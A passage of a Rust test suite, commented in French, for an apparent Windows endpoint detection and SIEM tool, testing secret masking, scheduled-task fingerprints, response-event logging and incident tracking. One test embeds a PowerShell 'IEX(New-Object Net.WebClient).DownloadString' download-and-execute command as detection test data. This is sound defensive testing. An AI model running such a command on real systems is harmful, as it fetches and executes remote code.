        let info = info_pour_cache(InfoProcessus::pour_test(r"C:\O\outil.exe", Some(&ligne), None));
        let publiee = info.ligne_publiee().expect("ligne");
        assert!(!fuite_du_secret(&publiee) && publiee.chars().count() <= LIGNE_CACHE, "cache, cas {i}, {} caractères", publiee.chars().count());
        assert!(info.ligne_commande.as_deref().is_some_and(|l| l.chars().count() == LIGNE_CACHE && l.contains(&SECRET_COUPE[..5])),
            "la détection lit la ligne non masquée");
        // 4688 sans ligne : la ligne prêtée par le cache vient avec sa copie masquée
        let sans = Creation4688 { pid: 10, image: r"C:\O\outil.exe".into(), ligne_commande: None, ppid: None, parent_image: None, heure: None };
        let pretee = info_depuis_4688(&sans, Some(&info));
        assert!(pretee.ligne_publiee().is_some_and(|l| !fuite_du_secret(&l)));
        // Remise au cache (ligne prêtée déjà coupée, 8 192 caractères) : la copie masquée reste
        assert!(info_pour_cache(pretee).ligne_publiee().is_some_and(|l| !fuite_du_secret(&l)));
    }
    // Ligne courte : entière, aucune copie gardée dans le cache (S324-06) ; la copie publiable est la ligne masquée
    let court = info_pour_cache(InfoProcessus::pour_test(r"C:\O\outil.exe", Some("outil -Password Zq7 -x"), None));
    assert!(!court.a_copie_masquee());
    assert!(court.ligne_publiee().as_deref() == Some("outil -Password *** -x"), "ligne courte masquée entière");
    // Copie déjà calculée pendant l'analyse d'un 4688 à ligne courte : retirée du cache
    let mut analyse = InfoProcessus::pour_test(r"C:\O\outil.exe", Some("outil -Password Zq7 -x"), None);
    analyse.poser_copie_masquee("outil -Password *** -x");
    assert!(!info_pour_cache(analyse).a_copie_masquee());
}

/// Audit de #324, S324-01 : `traiter_4688` masque la ligne une seule fois et partage le résultat entre la copie de l'arbre,
/// l'alerte et le cache (contrôle du source)
#[test]
fn traiter_4688_masque_une_seule_fois() {
    let src = include_str!("processus.rs");
    let corps = &src[src.find("pub(crate) fn traiter_4688(").unwrap()..];
    let corps = &corps[..corps.find("\n    }").unwrap()];
    assert_eq!(corps.matches("masquer_secrets").count(), 1, "un seul masquage dans traiter_4688");
    assert!(corps.contains("let masquee = c.ligne_commande.as_deref().map(commun::masquer_secrets);"));
    assert!(corps.contains("copie_pour_arbre(&c, masquee.as_deref())") && corps.contains("info.ligne_masquee = masquee;"));
    assert!(corps.find("info.ligne_masquee = masquee;") < corps.find("self.analyser(c.pid, &info);"), "copie posée avant l'analyse");
    assert!(corps.contains("info_pour_cache(info)"));
}

/// Relecture de #324, D1 : l'adresse de la marque « téléchargé depuis Internet » (HostUrl ou ReferrerUrl de
/// Zone.Identifier, texte externe) était coupée à 120 caractères avant d'être masquée, et l'origine publiée dans etat.json
/// (`Origine` des connexions) n'était jamais masquée : masquée sur l'adresse entière, puis coupée
#[test]
fn origine_internet_masquee_avant_de_couper() {
    // Le mot de passe commence à la position 115 : une coupe à 120 en garde les 5 premiers caractères, avant le « @ »
    for coupe in 100..=140 {
        let source = format!("https://{}:{SECRET_COUPE}@exemple.test/f.exe", "a".repeat(coupe - 9));
        let o = crate::reponse::Origine { zone: 3, source, age_jours: 5, hors_delai: false };
        let t = o.texte().expect("texte");
        assert!(!fuite_du_secret(&t) && t.starts_with("téléchargé depuis https://"), "coupe {coupe}");
    }
    let o = crate::reponse::Origine { zone: 3, source: format!("https://{}:{SECRET_COUPE}@exemple.test/f.exe", "a".repeat(106)), age_jours: 5, hors_delai: false };
    assert!(o.source.chars().take(120).collect::<String>().ends_with(&SECRET_COUPE[..5]), "placement du secret");
    // Publiée telle quelle : raisons du flux et champ `Origine` d'etat.json (contrôle du source)
    let moniteur = include_str!("moniteur.rs");
    assert!(moniteur.contains("let texte_origine = origine_fichier.as_ref().and_then(|o| o.texte());"));
    assert!(moniteur.contains("                origine: texte_origine,"));
}

/// Même défaut, commande d'une tâche planifiée bornée à 4 096 caractères (alerte PER-001/002) : la partie gardée est
/// masquée sur la commande entière ; l'empreinte reste celle de la commande non masquée (un changement se voit toujours)
#[test]
fn commande_tache_masquee_avant_de_couper() {
    use sha2::{Digest, Sha256};
    for (i, (avant, apres)) in SECRETS_A_CHEVAL.iter().enumerate() {
        let args = ligne_coupee("/c", 4096 - r"C:\O\outil.exe ".len(), avant, apres);
        let commande = format!(r"C:\O\outil.exe {args}");
        let mut l = Vec::new();
        crate::persistance::entrees_de_tache(&mut l, r"\Tache", true, &[crate::persistance::ActionTache::Exec(r"C:\O\outil.exe".into(), args)]);
        let e = l.first().expect("entrée");
        // Revue de #328, D2 : empreinte à clé (HMAC-SHA256) de la commande entière, plus jamais son SHA-256 nu
        let sha256: String = Sha256::digest(commande.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
        let empreinte = crate::persistance::empreinte_commande(&crate::persistance::source_tache(r"\Tache", 0), &commande);
        assert!(empreinte.len() == 67 && empreinte.starts_with("v2-") && e.commande.ends_with(&format!("hmac-sha256 {empreinte}]")) && !e.commande.contains(&sha256),
            "empreinte de la commande entière, cas {i}");
        assert!(e.empreinte == empreinte, "empreinte de l'entrée, cas {i}");
        let mut a = crate::persistance::alerter(e, "NOUVEAU");
        crate::commun::borner_alerte(&mut a);
        assert!(!fuite_du_secret(&a.raisons) && !fuite_du_secret(&e.commande), "cas {i}");
    }
    // Commande sous la borne : masquée entière (revue de #324, A324-6), la copie pour l'analyse garde la commande
    assert!(crate::persistance::commande_bornee("outil -Password Zq7", "") == ("outil -Password ***".to_string(), Some("outil -Password Zq7".to_string())), "commande courte masquée");
}

/// Audit de #324, S324-03 : une tâche de plus de 4 096 caractères publie sa commande secrets masqués ; la détection
/// (remarques PER, cible) lit la commande bornée NON masquée : un motif PRC-002 placé dans la valeur de -Password est vu
#[test]
fn tache_longue_detection_sur_commande_non_masquee() {
    let p = r"C:\Windows\System32\forfiles.exe";
    let args = format!(r#"/p C:\ /c "cmd /c powershell -nop -Password 'IEX(New-Object Net.WebClient).DownloadString(x)'" {}"#, "x".repeat(5000));
    let attendu = crate::processus::suspicion(&format!("{p} {args}")).expect("motif vu sur la commande brute");
    let mut l = Vec::new();
    crate::persistance::entrees_de_tache(&mut l, r"\Tache", true, &[crate::persistance::ActionTache::Exec(p.into(), args)]);
    let mut e = l.into_iter().next().expect("entrée");
    assert!(!e.commande.contains("IEX") && e.commande.contains("-Password"), "copie publiée masquée ({} caractères)", e.commande.chars().count());
    assert!(e.commande_pour_analyse().contains("IEX(New-Object Net.WebClient)"));
    // Comme `Persistance::verifier` (contrôle du source : la cible y est calculée sur la commande non masquée)
    assert!(include_str!("persistance.rs").contains("let brute = cible(e.commande_pour_analyse());"));
    e.cible = crate::persistance::cible(e.commande_pour_analyse());
    let remarque = crate::persistance::evaluer(&e);
    assert!(remarque.contains(attendu) && remarque.contains("commande tronquée"), "remarque de {} caractères", remarque.chars().count());
    // La copie pour l'analyse n'est jamais écrite (demarrage.json, etat.json)
    let json = serde_json::to_string(&e).expect("JSON");
    assert!(!json.contains("IEX") && !json.contains("CommandeAnalysee"), "JSON de {} octets", json.len());
}

/// Même défaut, événement d'une action de réponse (SIEM) : cible, message et déclencheur bornés à 300 caractères, masqués
/// avant (le SIEM masque à nouveau à l'enregistrement, sans effet sur un texte déjà masqué)
#[test]
fn evenement_reponse_masque_avant_de_couper() {
    for (i, (avant, apres)) in SECRETS_A_CHEVAL.iter().enumerate() {
        let texte = ligne_coupee("échec :", 300, avant, apres);
        for (j, e) in [crate::siem::evenement_reponse("tuer", &texte, false, "m", "d"), crate::siem::evenement_reponse("tuer", "1", false, &texte, "d"),
                  crate::siem::evenement_reponse("tuer", "1", false, "m", &texte)].into_iter().enumerate() {
            let (message, destination) = (crate::commun::masquer_secrets(&e.message), crate::commun::masquer_secrets(&e.destination));
            assert!(!fuite_du_secret(&message) && !fuite_du_secret(&destination), "cas {i}, champ {j}");
        }
    }
}

/// Audit du 2026-11-23, A-6-3 : purge du SIEM. 30 fichiers dont le dernier (celui du jour) dépasse le plafond : les 29
/// autres restent ; le fichier du jour n'est jamais supprimé, ni par l'âge ni par la taille ; au-delà de 30 jours, supprimé
#[test]
fn siem_purge_par_jour() {
    use crate::siem::{a_supprimer, PLAFOND_JOUR, TAILLE_MAX};
    let jours: Vec<String> = (1..=30).map(|j| format!("202611{j:02}")).collect();
    let mut fichiers: Vec<(String, u64)> = jours.iter().map(|j| (j.clone(), 10 * 1024 * 1024)).collect();
    fichiers[29].1 = 3 * TAILLE_MAX;
    assert!(a_supprimer(&fichiers, "20261024", "20261130").is_empty(), "le jour en excès ne chasse pas les autres");
    // Total au-delà de 1 Go sans le jour courant : les plus anciens partent, jamais le jour courant
    let gros: Vec<(String, u64)> = jours.iter().map(|j| (j.clone(), TAILLE_MAX / 10)).collect();
    let s = a_supprimer(&gros, "20261024", "20261130");
    assert!(!s.is_empty() && s.iter().all(|(i, taille)| *taille && *i < 29), "{s:?}");
    assert_eq!(s.iter().map(|x| x.0).collect::<Vec<_>>(), (0..s.len()).collect::<Vec<_>>(), "les plus anciens d'abord");
    // Âge : avant la limite, supprimé (pas « par la taille »), le jour courant jamais, même daté d'avant la limite
    let vieux = vec![("20261001".to_string(), 1), ("20261124".to_string(), 1), ("20261130".to_string(), 1)];
    assert_eq!(a_supprimer(&vieux, "20261101", "20261130"), [(0, false)]);
    assert!(a_supprimer(&[("20261001".to_string(), 1)], "20261101", "20261001").is_empty(), "jour courant gardé");
    // Plafond par jour : 1 Go / 30
    use crate::siem::place_du_jour;
    assert_eq!(PLAFOND_JOUR, TAILLE_MAX / 30);
    assert!(place_du_jour(0, 100) && place_du_jour(PLAFOND_JOUR - 101, 100));
    assert!(!place_du_jour(PLAFOND_JOUR - 100, 100) && !place_du_jour(u64::MAX, 1), "plafond atteint, sans dépassement d'entier");
}

/// Actions de réponse dans le SIEM, pour la chronologie : l'événement porte l'action, la cible, le résultat et le
/// déclencheur ; le moniteur l'écrit après chaque commande de réponse et pour les blocages automatiques et leur levée
#[test]
fn reponse_journalisee_dans_le_siem() {
    use crate::siem::{evenement_reponse, ACTIONS_DE_REPONSE};
    let e = evenement_reponse("bloquerIp", "203.0.113.5", true, "IP bloquée", "commande d'administrateur");
    assert_eq!((e.source.as_str(), e.type_.as_str(), e.niveau.as_str(), e.destination.as_str()), ("reponse", "bloquerIp", "Info", "203.0.113.5"));
    assert!(e.message.contains("réussi") && e.message.contains("commande d'administrateur"), "{}", e.message);
    let e = evenement_reponse("quarantaine", r"C:\x\a.exe", false, "fichier introuvable", "commande d'administrateur");
    assert_eq!(e.niveau, "Alerte");
    assert!(e.message.contains("refusé ou en échec") && e.message.contains("fichier introuvable"));
    let e = evenement_reponse("tuer", "1234", true, &"x".repeat(5000), "automatique : règle");
    assert!(e.message.chars().count() < 500, "message borné");
    // Audit de #94, S94-01 : cible venue du canal, même refusée par la validation : bornée et nettoyée
    let cible = format!("a\u{202E}b\n{}", "y".repeat(70_000));
    let e = evenement_reponse("bloquer", &cible, false, "nom refusé", "commande d'administrateur");
    assert!(e.message.chars().count() < 1000 && e.destination.chars().count() <= 300, "cible bornée");
    assert!(!e.message.contains('\u{202E}') && !e.message.contains('\n') && e.message.starts_with("bloquer a?b?"), "{}", &e.message[..40]);
    for a in ["bloquer", "bloquerIp", "debloquer", "tuer", "suspendre", "quarantaine", "restaurer", "isolerProgramme", "panique"] {
        assert!(ACTIONS_DE_REPONSE.contains(&a), "{a}");
    }
    for a in ["config", "reglages", "verification", "exception"] {
        assert!(!ACTIONS_DE_REPONSE.contains(&a), "{a} n'est pas une action de réponse");
    }
    // Contrôle du source : les appels Windows des actions ne s'exécutent pas en test
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let x = m.find("pub fn executer(").unwrap();
    let corps = &m[x..x + 1200];
    assert!(corps.contains("crate::siem::reponse(&action, &cible, r.ok, &r.message, \"commande d'administrateur\")"));
    assert!(m.contains("crate::siem::reponse(\"bloquerIp\", ip, r.ok, &r.message, &format!(\"automatique : {raison}\"))"));
    assert!(m.contains("crate::siem::reponse(\"debloquer\", &c, r.ok, &r.message, &format!(\"automatique : {pourquoi}\"))"));
    // Suspension automatique d'un programme qui touche un leurre (relecture de #94, D1) : journalisée à chaque tentative
    let v = include_str!("vol_donnees.rs").replace("\r\n", "\n");
    assert!(v.contains("if tentee { suspension_leurre(pid, &programme, &attendu, &file) }"));
    assert!(v.contains("crate::siem::reponse(\"suspendre\", &pid.to_string(), suspendu, &message,"));
}

// ------------------------------------------------------------ phase 4, PR 4.2 : suivi des incidents

fn alerte_incident(niveau: &str, chemin: &str, regle: &str, heure_utc: &str) -> crate::commun::Alerte {
    crate::commun::Alerte { id: crate::commun::nouvel_id(), heure: "2026-10-27 08:00:00".into(), heure_utc: heure_utc.into(), niveau: niveau.into(),
                            chemin: chemin.into(), regle: regle.into(), raisons: "r".into(), ..Default::default() }
}

const T0: &str = "2026-10-27T07:00:00Z";

fn t0() -> i64 {
    crate::commun::secondes_utc(T0).unwrap()
}

#[test]
fn incident_secondes_utc_inverse_de_l_heure() {
    use crate::commun::{heure_utc_de, secondes_utc};
    use std::time::{Duration, UNIX_EPOCH};
    for s in [0u64, 951_868_800, 1_709_251_199, 1_767_225_599, 1_792_891_800] {
        assert_eq!(secondes_utc(&heure_utc_de(UNIX_EPOCH + Duration::from_secs(s))), Some(s as i64));
    }
    for mauvais in ["", "2026-10-27 07:00:00", "2026-13-01T00:00:00Z", "2026-10-27T07:00:00", "+026-10-27T07:00:00Z", "2026-10-27T25:00:00Z"] {
        assert_eq!(secondes_utc(mauvais), None, "{mauvais}");
    }
}

#[test]
fn incident_alerte_ouvre_un_incident() {
    use crate::incidents::{appliquer, EtatIncident, Effet};
    let mut s = Vec::new();
    assert_eq!(appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", T0), t0()), Effet::Suivi);
    assert_eq!(s.len(), 1);
    assert_eq!((s[0].etat, s[0].niveau.as_str(), s[0].nombre_alertes, s[0].modele), (EtatIncident::Ouvert, "Alerte", 1, 1));
    assert_eq!(s[0].entite, r"programme:c:\outils\a.exe");
    assert_eq!(s[0].regles, ["PER-001"]);
}

#[test]
fn incident_info_n_ouvre_rien() {
    use crate::incidents::{appliquer, Effet};
    let mut s = Vec::new();
    assert_eq!(appliquer(&mut s, &alerte_incident("Info", r"C:\Outils\a.exe", "RES-003", T0), t0()), Effet::Rien);
    assert!(s.is_empty());
}

#[test]
fn incident_meme_entite_rejoint() {
    use crate::incidents::appliquer;
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", T0), t0());
    // Même chemin (casse comprise), moins de 24 h : rejoint ; règle ajoutée une fois
    appliquer(&mut s, &alerte_incident("Alerte", r"c:\OUTILS\a.exe", "RES-002", "2026-10-27T10:00:00Z"), t0() + 3 * 3600);
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "RES-002", "2026-10-27T11:00:00Z"), t0() + 4 * 3600);
    assert_eq!((s.len(), s[0].nombre_alertes, s[0].regles.len()), (1, 3, 2));
    assert_eq!(s[0].derniere_activite_utc, "2026-10-27T11:00:00Z");
    // Plus de 24 h sans activité : nouvel incident
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", "2026-10-28T12:00:00Z"), t0() + 29 * 3600);
    assert_eq!(s.len(), 2);
    // Résumés bornés : 5 premiers et 5 derniers
    for k in 0..30 {
        appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", "2026-10-28T12:30:00Z"), t0() + 29 * 3600 + k);
    }
    assert_eq!((s[1].alertes.len(), s[1].nombre_alertes), (10, 31));
}

#[test]
fn incident_meme_nom_autre_chemin_separe() {
    use crate::incidents::{appliquer, entite};
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "RES-002", T0), t0());
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Users\essai\AppData\Local\Temp\chrome.exe", "RES-002", T0), t0());
    assert_eq!(s.len(), 2, "deux chrome.exe à des chemins différents");
    // Sans chemin : destination, sinon règle ; jamais le nom seul
    let mut a = alerte_incident("Alerte", "", "DNS-001", T0);
    a.processus = "chrome".into();
    a.destination = "malveillant.example".into();
    assert_eq!(entite(&a), "destination:malveillant.example");
    a.destination = String::new();
    assert_eq!(entite(&a), "regle:DNS-001");
    a.chemin = "?".into();
    assert_eq!(entite(&a), "regle:DNS-001", "chemin inconnu (« ? ») ignoré");
    // Audit de #95, S95-05 : deux chemins longs qui ne diffèrent qu'à la fin restent deux entités, bornées
    let long = format!(r"C:\Outils\{}", "dossier\\".repeat(60));
    let (e1, e2) = (entite(&alerte_incident("Alerte", &format!("{long}a.exe"), "PER-001", T0)), entite(&alerte_incident("Alerte", &format!("{long}b.exe"), "PER-001", T0)));
    assert_ne!(e1, e2);
    assert!(e1.chars().count() <= 280 && e2.chars().count() <= 280, "{}", e1.chars().count());
}

#[test]
fn incident_clos_jamais_rouvert_en_silence() {
    use crate::incidents::{appliquer, transition, EtatIncident};
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", T0), t0());
    let premier = s[0].id.clone();
    transition(&mut s[0], EtatIncident::Clos, "Resolu", "", "S-1-5-32-544", "h", T0).unwrap();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", T0), t0() + 60);
    assert_eq!(s.len(), 2, "récidive : nouvel incident");
    assert_eq!((s[0].etat, s[1].etat), (EtatIncident::Clos, EtatIncident::Ouvert));
    assert_eq!(s[1].precedent, premier);
}

#[test]
fn incident_niveau_ne_baisse_pas() {
    use crate::incidents::appliquer;
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Critique", r"C:\Outils\a.exe", "LEU-002", T0), t0());
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "RES-002", T0), t0() + 10);
    assert_eq!(s[0].niveau, "Critique");
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "RES-002", T0), t0());
    appliquer(&mut s, &alerte_incident("Critique", r"C:\Outils\a.exe", "LEU-002", T0), t0() + 10);
    assert_eq!(s[0].niveau, "Critique", "monte");
}

#[test]
fn incident_transition_interdite_refusee() {
    use crate::incidents::{appliquer, transition, EtatIncident::*};
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", T0), t0());
    let i = &mut s[0];
    assert!(transition(i, Ouvert, "", "", "S-1-5-32-544", "h", T0).is_err(), "Ouvert vers Ouvert");
    assert!(transition(i, Clos, "", "", "S-1-5-32-544", "h", T0).is_err(), "clôture sans motif");
    assert!(transition(i, Clos, "Oublie", "", "S-1-5-32-544", "h", T0).is_err(), "motif inconnu");
    assert!(transition(i, PrisEnCharge, "Resolu", "", "S-1-5-32-544", "h", T0).is_err(), "motif hors clôture");
    assert!(transition(i, PrisEnCharge, "", "", "", "h", T0).is_err(), "auteur inconnu (S95-03)");
    assert!(i.transitions.is_empty() && i.etat == Ouvert, "rien d'écrit");
    transition(i, PrisEnCharge, "", "vu par le prestataire", "S-1-5-32-544", "h1", T0).unwrap();
    transition(i, Clos, "FauxPositif", "", "S-1-5-32-544", "h2", T0).unwrap();
    assert!(transition(i, PrisEnCharge, "", "", "S-1-5-32-544", "h3", T0).is_err(), "Clos vers PrisEnCharge");
    assert_eq!((i.etat, i.motif_cloture.as_str(), i.transitions.len()), (Clos, "FauxPositif", 2));
    assert_eq!((i.transitions[0].de, i.transitions[0].vers, i.transitions[0].auteur.as_str()), (Ouvert, PrisEnCharge, "S-1-5-32-544"));
    // Réouverture explicite : le motif est effacé, l'historique garde la clôture
    transition(i, Ouvert, "", "nouvelle analyse", "S-1-5-32-544", "h4", T0).unwrap();
    assert_eq!((i.etat, i.motif_cloture.as_str(), i.transitions.len()), (Ouvert, "", 3));
}

#[test]
fn incident_note_bornee_et_nettoyee() {
    use crate::incidents::{appliquer, transition, EtatIncident::*};
    let mut s = Vec::new();
    appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\a.exe", "PER-001", T0), t0());
    for note in ["x".repeat(10_000), "a\nb".to_string(), "texte \u{202E}inversé".to_string(), "\u{200B}".to_string()] {
        assert!(transition(&mut s[0], PrisEnCharge, "", &note, "S-1-5-32-544", "h", T0).is_err(), "{note:?}");
    }
    assert!(s[0].transitions.is_empty());
    assert!(transition(&mut s[0], PrisEnCharge, "", &"é".repeat(300), "S-1-5-32-544", "h", T0).is_ok(), "300 caractères");
}

#[test]
fn incident_purge_clos_d_abord() {
    use crate::incidents::{appliquer, transition, Effet, EtatIncident, MAX_INCIDENTS};
    let mut s = Vec::new();
    for k in 0..MAX_INCIDENTS {
        appliquer(&mut s, &alerte_incident("Alerte", &format!(r"C:\Outils\{k}.exe"), "PER-001", T0), t0());
    }
    transition(&mut s[7], EtatIncident::Clos, "Resolu", "", "S-1-5-32-544", "h", T0).unwrap();
    let clos = s[7].id.clone();
    // 501e : le clos part, aucun non clos
    assert_eq!(appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\nouveau.exe", "PER-001", T0), t0()), Effet::Suivi);
    assert_eq!(s.len(), MAX_INCIDENTS);
    assert!(!s.iter().any(|i| i.id == clos));
    assert_eq!(s.iter().filter(|i| i.etat != EtatIncident::Clos).count(), MAX_INCIDENTS);
    // Plein de non clos : la nouvelle entité n'est pas suivie (comptée par l'appelant), la jonction reste possible
    assert_eq!(appliquer(&mut s, &alerte_incident("Alerte", r"C:\Outils\encore.exe", "PER-001", T0), t0()), Effet::NonSuivi);
    assert_eq!(s.len(), MAX_INCIDENTS);
    assert_eq!(appliquer(&mut s, &alerte_incident("Critique", r"C:\Outils\3.exe", "LEU-002", T0), t0() + 5), Effet::Suivi);
    // Fichier relu de plus de 500 incidents : les clos partent d'abord, les non clos jamais ; le surplus est compté
    use crate::incidents::{purger, IncidentSuivi};
    let mut relu: Vec<IncidentSuivi> = (0..MAX_INCIDENTS + 1).map(|k| IncidentSuivi { id: format!("n{k}"), ..Default::default() }).collect();
    relu.push(IncidentSuivi { id: "clos".into(), etat: EtatIncident::Clos, ..Default::default() });
    assert_eq!(purger(&mut relu), 1, "un non clos de trop, compté");
    assert_eq!(relu.len(), MAX_INCIDENTS + 1);
    assert!(!relu.iter().any(|i| i.id == "clos") && relu[0].id == "n0", "le clos est parti, aucun non clos");
}

#[test]
fn incident_fichier_mal_forme_tolere() {
    use crate::incidents::lire_suivi_texte;
    let texte = format!(r#"[{{"Id":"a1","Niveau":"Alerte","Etat":"Ouvert","Entite":"regle:PER-001"}}, {{"Id":5}}, "texte",
        {{"Id":"a2","Etat":"Clos","Transitions":[{{"De":"Ouvert","Vers":"Clos","Note":"{}"}}],"Alertes":[{}]}}]"#,
        "n".repeat(5000), (0..40).map(|k| format!(r#"{{"Id":"r{k}"}}"#)).collect::<Vec<_>>().join(","));
    let (s, ecartes) = lire_suivi_texte(&texte).unwrap();
    assert_eq!((s.len(), ecartes), (2, 2));
    assert_eq!(s[1].transitions[0].note.chars().count(), crate::incidents::MAX_NOTE, "note relue bornée");
    assert_eq!(s[1].alertes.len(), 10, "résumés relus bornés");
    assert_eq!((s[1].alertes[0].id.as_str(), s[1].alertes[9].id.as_str()), ("r0", "r39"));
    assert!(lire_suivi_texte("{}").is_none() && lire_suivi_texte("pas du json").is_none());
    torturer_texte("[{\"Id\":\"a\",\"Etat\":\"Clos\"}]", &mut |t| { let _ = lire_suivi_texte(t); });
}

/// Commande `incident` : validée champ par champ ; l'auteur ne vient jamais de la commande, mais du jeton du client
#[test]
fn incident_commande_validee_et_auteur_du_jeton() {
    use crate::commun::Commande;
    use crate::validation::{autorisee, valider, Client};
    let c = |cible: &str, valeur: &str, type_: Option<&str>, raison: Option<&str>| Commande {
        action: Some("incident".into()), cible: Some(cible.into()), valeur: Some(valeur.into()), type_: type_.map(Into::into),
        raison: raison.map(Into::into), ..Default::default() };
    assert!(valider(&c("01dd6556a152bba9-000029b8-0000", "PrisEnCharge", None, None)).is_ok());
    assert!(valider(&c("01dd6556a152bba9-000029b8-0000", "Clos", Some("Resolu"), Some("corrigé"))).is_ok());
    assert!(valider(&c("../x", "Clos", Some("Resolu"), None)).is_err(), "identifiant");
    assert!(valider(&c("01dd6556a152bba9-000029b8-0000", "Supprime", None, None)).is_err(), "état");
    assert!(valider(&c("01dd6556a152bba9-000029b8-0000", "Clos", Some("Ignore"), None)).is_err(), "motif");
    assert!(valider(&c("01dd6556a152bba9-000029b8-0000", "Clos", Some("Resolu"), Some(&"x".repeat(301)))).is_err(), "note");
    assert!(autorisee("incident", Client::Administrateur) && !autorisee("incident", Client::Autre));
    let lu: Commande = serde_json::from_str(r#"{"Action":"incident","Cible":"x","Valeur":"Clos","Auteur":"S-1-5-18"}"#).unwrap();
    assert!(lu.auteur.is_empty(), "auteur jamais pris dans la commande");
    let canal = include_str!("canal.rs").replace("\r\n", "\n");
    assert!(canal.contains("let (client, sid) = crate::natif::identite_client_tube(tube);") && canal.contains("c.auteur = sid;"));
}

/// Audit de #95, S95-01 : 500 incidents au pire (toutes les listes et tous les textes à leur borne, en caractères de
/// 4 octets) tiennent sous la taille maximale de lecture du suivi : un suivi plein ne se fige jamais au redémarrage
#[test]
fn incident_suivi_plein_pire_cas() {
    use crate::incidents::{borner_incident, IncidentSuivi, ResumeAlerte, Transition, MAX_INCIDENTS, TAILLE_MAX_SUIVI};
    let x: String = "\u{10FFFF}".repeat(5000);
    let r = ResumeAlerte { id: x.clone(), heure: x.clone(), heure_utc: x.clone(), niveau: x.clone(), regle: x.clone(), processus: x.clone(),
                           chemin: x.clone(), destination: x.clone(), raisons: x.clone() };
    let tr = Transition { heure: x.clone(), heure_utc: x.clone(), motif: x.clone(), auteur: x.clone(), note: x.clone(), ..Default::default() };
    let mut i = IncidentSuivi { modele: u32::MAX, id: x.clone(), ouverture: x.clone(), ouverture_utc: x.clone(), derniere_activite_utc: x.clone(),
                                niveau: x.clone(), entite: x.clone(), regles: vec![x.clone(); 100], motif_cloture: x.clone(), precedent: x.clone(),
                                alertes: vec![r; 100], nombre_alertes: u32::MAX, transitions: vec![tr; 100], ..Default::default() };
    borner_incident(&mut i);
    let octets = serde_json::to_vec(&i).unwrap().len() as u64;
    assert!(octets * MAX_INCIDENTS as u64 + 1024 < TAILLE_MAX_SUIVI, "pire cas : {octets} octets par incident, {} Mo pour 500", octets * 500 / 1_048_576);
    // Les résumés créés en direct ont les mêmes bornes et le même nettoyage (S95-02)
    let mut a = alerte_incident("Alerte", &format!(r"C:\Outils\{}\a.exe", "\u{202E}".repeat(2000)), "PER-001", T0);
    a.processus = "p".repeat(5000);
    let mut s = Vec::new();
    crate::incidents::appliquer(&mut s, &a, t0());
    let mut relu = s[0].clone();
    borner_incident(&mut relu);
    assert_eq!(relu, s[0], "créé et relu identiques : l'entité relue retrouve son incident");
    assert!(!s[0].entite.contains('\u{202E}') && !s[0].alertes[0].chemin.contains('\u{202E}'));
}

/// Relecture de #95, D1 : suivi lu en partie, copie mise de côté avant la réécriture ; trop grand, mis de côté ;
/// illisible, jamais réécrit
#[test]
fn incident_decision_au_demarrage() {
    use crate::incidents::{decision_suivi, DecisionSuivi, TAILLE_MAX_SUIVI};
    assert_eq!(decision_suivi(false, 0, None), DecisionSuivi::Vide);
    assert!(matches!(decision_suivi(true, 10, Some(r#"[{"Id":"a"}]"#)), DecisionSuivi::Lire(s) if s.len() == 1));
    assert!(matches!(decision_suivi(true, 10, Some(r#"[{"Id":"a"}, {"Id":5}]"#)), DecisionSuivi::LirePartiel(s, 1) if s.len() == 1));
    assert_eq!(decision_suivi(true, TAILLE_MAX_SUIVI + 1, None), DecisionSuivi::TropGrand);
    assert_eq!(decision_suivi(true, 10, None), DecisionSuivi::Illisible, "droits refusés");
    assert_eq!(decision_suivi(true, 10, Some("{}")), DecisionSuivi::Illisible, "pas un tableau");
    // Branchement : écriture permise seulement si la mise de côté a réussi
    let s = include_str!("incidents.rs").replace("\r\n", "\n");
    assert!(s.contains("let ok = mettre_de_cote(&f, \"partiel\", true);") && s.contains("(s, ok)"));
    assert!(s.contains("let ok = mettre_de_cote(&f, \"trop-grand\", false);") && s.contains("(Vec::new(), ok)"));
}

// ------------------------------------------------------------ phase 4, PR 4.3 : chronologie et entité des corrélations

fn evenement_chrono(source: &str, heure_utc: &str, seq: u64, champs: &[(&str, &str)]) -> crate::siem::Evenement {
    let mut e = crate::siem::Evenement { source: source.into(), heure_utc: heure_utc.into(), seq, heure: "h".into(), niveau: "Info".into(),
                                         message: format!("{source} {seq}"), ..Default::default() };
    for (c, v) in champs {
        match *c {
            "processus" => e.processus = v.to_string(),
            "ip" => e.ip = v.to_string(),
            "destination" => e.destination = v.to_string(),
            "utilisateur" => e.utilisateur = v.to_string(),
            "regle" => e.regle = v.to_string(),
            "message" => e.message = v.to_string(),
            _ => panic!("{c}"),
        }
    }
    e
}

fn incident_chrono(entite: &str) -> crate::incidents::IncidentSuivi {
    crate::incidents::IncidentSuivi { id: "i1".into(), entite: entite.into(), ouverture_utc: "2026-10-27T07:00:00Z".into(),
                                      derniere_activite_utc: "2026-10-27T08:00:00Z".into(), ..Default::default() }
}

/// Corrélations du SIEM : l'entité est la source (adresse ou compte), et R1 puis R2 de la même source rejoignent le même
/// incident ; deux sources font deux incidents
#[test]
fn chronologie_entite_des_correlations() {
    use crate::siem::Correlation;
    let mut c = Correlation::default();
    let mut entites = Vec::new();
    for ip in ["192.0.2.10", "192.0.2.11"] {
        for _ in 0..5 {
